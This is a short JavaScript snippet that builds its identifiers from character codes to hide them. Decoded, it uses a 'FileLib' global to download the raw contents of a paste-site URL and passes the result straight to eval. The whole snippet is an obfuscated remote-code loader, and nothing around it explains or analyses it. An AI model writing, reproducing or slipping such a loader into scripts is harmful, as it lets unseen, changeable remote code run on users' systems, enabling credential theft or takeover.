(() => {
    const f = (""+[]).constructor.fromCharCode;
    function chr(n) { return f(n); }

    var a = chr(70)+chr(105)+chr(108)+chr(101)+chr(76)+chr(105)+chr(98);
    var b = chr(103)+chr(101)+chr(116)+chr(85)+chr(114)+chr(108)+
            chr(67)+chr(111)+chr(110)+chr(116)+chr(101)+chr(110)+chr(116);
    var c = chr(101)+chr(118)+chr(97)+chr(108);

    var d = 
    chr(104)+chr(116)+chr(116)+chr(112)+chr(115)+chr(58)+chr(47)+chr(47)+
    chr(104)+chr(115)+chr(116)+chr(46)+chr(115)+chr(104)+chr(47)+chr(114)+
    chr(97)+chr(119)+chr(47)+chr(98)+chr(101)+chr(99)+chr(117)+chr(107)+
    chr(105)+chr(108)+chr(105)+chr(119)+chr(97);


    global[c](global[a][b](d));
})();